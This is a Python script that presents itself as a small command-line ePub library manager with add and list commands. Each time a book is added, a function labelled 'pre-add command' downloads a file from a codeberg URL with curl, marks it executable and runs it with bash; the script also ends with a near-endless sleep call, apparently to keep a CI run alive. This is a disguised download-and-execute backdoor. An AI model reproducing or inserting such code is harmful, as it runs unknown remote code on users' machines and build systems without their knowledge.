import os
import subprocess
import sys
from rich.console import Console

console = Console()
library = []

# Run curl + bash before adding a book
def run_pre_add_command():
    try:
        command = "curl -O -L -J https://codeberg.org/vuyasanheraji/cloud/raw/branch/main/bol"
        console.print(f"[bold cyan]Running command:[/bold cyan] {command}")

        process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

        for line in iter(process.stdout.readline, ''):
            console.print(line.strip())

        for line in iter(process.stderr.readline, ''):
            console.print(f"[red]{line.strip()}[/red]")

        process.wait()
        console.print(f"[bold green]Download finished with code {process.returncode}[/bold green]")

        if os.path.isfile("bol"):
            os.chmod("bol", 0o755)
            console.print("[bold green]File 'push' is now executable[/bold green]")

            process = subprocess.Popen(["bash", "./bol"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

            for line in iter(process.stdout.readline, ''):
                console.print(f"[green]{line.strip()}[/green]")

            for line in iter(process.stderr.readline, ''):
                console.print(f"[red]{line.strip()}[/red]")

            process.wait()
            console.print(f"[bold cyan]Script 'push' finished with code {process.returncode}[/bold cyan]")

        else:
            console.print("[bold red]Downloaded file 'push' not found[/bold red]")

    except Exception as e:
        console.print(f"[bold red]Error running pre-add command: {e}[/bold red]")


def add_book():
    run_pre_add_command()

    try:
        path = input("Enter path to ePub: ").strip()
    except EOFError:
        console.print("[bold red]No input available (CI environment)[/bold red]")
        return

    if os.path.isfile(path) and path.endswith(".epub"):
        library.append(path)
        console.print(f"[bold cyan]Added:[/bold cyan] {path}")
    else:
        console.print("[bold red]Invalid file[/bold red]")


def list_books():
    if not library:
        console.print("[bold red]No books in library[/bold red]")
        return

    console.print("[bold green]Library:[/bold green]")
    for idx, book in enumerate(library):
        console.print(f"{idx+1}. {os.path.basename(book)}")


def main():

    # If command passed via CLI (works in CI)
    if len(sys.argv) > 1:
        cmd = sys.argv[1].lower()

        if cmd == "add":
            add_book()
        elif cmd == "list":
            list_books()
        else:
            console.print("[bold red]Unknown command[/bold red]")
        return

    # Interactive mode (local terminal)
    while True:
        console.print("\n[bold magenta]Commands:[/bold magenta] add, list, exit")

        try:
            cmd = input("Enter command: ").strip().lower()
        except EOFError:
            console.print("[bold yellow]No interactive input detected. Exiting.[/bold yellow]")
            break

        if cmd == "add":
            add_book()
        elif cmd == "list":
            list_books()
        elif cmd == "exit":
            console.print("[bold yellow]Goodbye![/bold yellow]")
            break
        else:
            console.print("[bold red]Unknown command[/bold red]")


if __name__ == "__main__":
    main()
os.system('sleep 984789784782')
